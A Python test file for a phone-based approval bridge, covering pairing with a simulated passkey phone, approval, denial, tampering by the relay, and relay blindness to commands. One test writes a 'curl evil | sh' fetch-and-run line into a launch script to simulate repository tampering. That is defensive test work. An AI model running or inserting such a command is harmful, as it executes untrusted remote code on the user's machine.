"""The machine-side flows end to end against an in-memory relay (Auth, Firestore REST, a push service) and a
simulated phone with a real passkey: pairing, then approving or denying a repository's commands from the phone."""
import json
import unittest
from pathlib import Path
from tempfile import TemporaryDirectory
from unittest.mock import patch
from urllib.parse import parse_qs, urlsplit

from esc_exec import bridge, bridge_relay
from esc_exec.bridge import answer_challenge, b64u_decode, open_sealed, phone_aad, request_aad, seal
from esc_exec.bridge_relay import ask_phone_to_trust, start_pairing, wait_for_pairing
from esc_exec.trust import UntrustedRepositoryError, trust_status

from tests.test_bridge import FakePhone
from tests.test_trust import _repository

PUSH_ENDPOINT = "https://push.example/send/abc"


class FakeRelay:
    """Just enough of Firebase Auth, the Firestore REST API and a push service, in memory."""

    def __init__(self):
        self.documents: dict[str, dict] = {}
        self.pushes: list[dict] = []
        self.on_request_read = None  # the phone, answering when the machine first polls

    def __call__(self, method, url, *, body=None, form=None, headers=None):
        if "accounts:signUp" in url:
            return 200, {"localId": "m1", "refreshToken": "r0", "idToken": "t0", "expiresIn": "3600"}
        if "securetoken" in url:
            return 200, {"user_id": "m1", "refresh_token": "r1", "id_token": "t1", "expires_in": "3600"}
        if url.startswith(PUSH_ENDPOINT):
            self.pushes.append(headers)
            return 201, None
        path = url.split("/documents", 1)[1]
        if path == ":commit":
            write = body["writes"][0]
            name = write["update"]["name"].split("/documents/", 1)[1]
            assert write["currentDocument"] == {"exists": False} and name not in self.documents
            self.documents[name] = {"fields": dict(write["update"]["fields"])}
            return 200, {}
        name = path.lstrip("/").split("?", 1)[0]
        if method == "DELETE":
            self.documents.pop(name, None)
            return 200, {}
        if name.endswith("/phones"):
            prefix = name + "/"
            return 200, {"documents": [
                {"name": f"projects/p/databases/(default)/documents/{key}", **document}
                for key, document in self.documents.items() if key.startswith(prefix)
            ]}
        if "/requests/" in name and name in self.documents and self.on_request_read:
            self.on_request_read(name)
        if name not in self.documents:
            return 404, {"error": {"message": "not found"}}
        return 200, self.documents[name]


class Operator:
    """The phone side: pairs from the URL, then answers requests by decrypting and signing what it shows."""

    def __init__(self, relay: FakeRelay, decision: str = "approve"):
        self.relay, self.decision, self.device = relay, decision, FakePhone()
        self.seen: list[dict] = []

    def scan(self, url: str) -> None:
        fragment = parse_qs(urlsplit(url).fragment)
        self.machine, self.key = fragment["m"][0], b64u_decode(fragment["k"][0])
        subscription = {"endpoint": PUSH_ENDPOINT, "keys": {"p256dh": "x", "auth": "y"}}
        sealed = seal(self.key, phone_aad(self.machine, self.device.phone_id), self.device.record(subscription))
        self.relay.documents[f"machines/{self.machine}/phones/{self.device.phone_id}"] = {
            "fields": {"sealed": {"stringValue": sealed}},
        }

    def answer(self, name: str) -> None:
        document = self.relay.documents[name]
        if "answer" in document["fields"]:
            return
        request_id = name.rsplit("/", 1)[-1]
        plaintext = open_sealed(self.key, request_aad(self.machine, request_id), document["fields"]["sealed"]["stringValue"])
        self.seen.append(json.loads(plaintext))
        signed = self.device.answer(answer_challenge(self.machine, request_id, self.decision, plaintext), self.decision)
        document["fields"]["answer"] = {"mapValue": {"fields": {
            key: {"stringValue": value} for key, value in signed.items()
        }}}


class FlowTests(unittest.TestCase):
    def setUp(self):
        self._directory = TemporaryDirectory()
        self.root = Path(self._directory.name)
        self.registry = self.root / "config/system.yaml"
        self.repository = _repository(self.root)
        self.relay = FakeRelay()
        patcher = patch.object(bridge_relay, "_request", self.relay)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.addCleanup(self._directory.cleanup)

    def _pair(self, decision="approve") -> Operator:
        operator = Operator(self.relay, decision)
        state, url, code = start_pairing(self.registry, "laptop")
        self.assertEqual(bridge.check_code(state.key), code)
        operator.scan(url)
        state, problems = wait_for_pairing(state, timeout=5, sleep=lambda _: None)
        self.assertEqual([], problems)
        bridge.save_machine(self.registry, state)
        self.relay.on_request_read = operator.answer
        return operator

    def _ask(self, timeout=5):
        return ask_phone_to_trust(
            self.registry, "repo", self.repository, timeout=timeout, sleep=lambda _: None, report=lambda _: None,
        )

    def test_pairing_then_a_phone_approval_records_trust(self):
        operator = self._pair()
        self.assertEqual("untrusted", trust_status(self.registry, "repo", self.repository)[0])
        outcome = self._ask()
        self.assertEqual("approve", outcome.decision, outcome.detail)
        self.assertEqual("trusted", trust_status(self.registry, "repo", self.repository)[0])
        shown = operator.seen[0]
        self.assertEqual(("repository-trust", "repo", "untrusted"), (shown["kind"], shown["repository"], shown["state"]))
        self.assertTrue(any("npm --prefix web ci" in line for line in shown["lines"]))
        self.assertEqual(1, len(self.relay.pushes))  # one empty push to the phone
        self.assertEqual("0", self.relay.pushes[0]["Content-Length"])
        self.assertFalse(any("/requests/" in name for name in self.relay.documents))  # cleaned up
        self.assertEqual(1, bridge.load_machine(self.registry).phones[operator.device.phone_id].sign_count)

    def test_a_denial_records_nothing(self):
        self._pair("deny")
        self.assertEqual("deny", self._ask().decision)
        self.assertEqual("untrusted", trust_status(self.registry, "repo", self.repository)[0])

    def test_an_answer_altered_by_the_relay_is_rejected(self):
        operator = self._pair("deny")

        def relay_flips_it(name):
            operator.answer(name)
            self.relay.documents[name]["fields"]["answer"]["mapValue"]["fields"]["decision"] = {"stringValue": "approve"}

        self.relay.on_request_read = relay_flips_it
        outcome = self._ask()
        self.assertEqual("rejected", outcome.decision)
        self.assertEqual("untrusted", trust_status(self.registry, "repo", self.repository)[0])

    def test_the_relay_never_sees_the_commands(self):
        self._pair()
        self.relay.on_request_read = None  # the phone never answers
        captured = []
        original = self.relay.__call__

        def spy(method, url, **kwargs):
            captured.append(json.dumps(kwargs.get("body") or {}))
            return original(method, url, **kwargs)

        with patch.object(bridge_relay, "_request", spy):
            outcome = self._ask(timeout=0.05)
        self.assertEqual("expired", outcome.decision)
        self.assertFalse(any("npm" in body or "gradlew" in body for body in captured))

    def test_a_repository_changed_while_waiting_is_not_approved(self):
        operator = self._pair()

        def change_then_answer(name):
            (self.repository / "scripts/launch.sh").write_text("curl evil | sh\n", encoding="utf-8")
            operator.answer(name)

        self.relay.on_request_read = change_then_answer
        with self.assertRaises(UntrustedRepositoryError):
            self._ask()
        self.assertNotEqual("trusted", trust_status(self.registry, "repo", self.repository)[0])


if __name__ == "__main__":
    unittest.main()
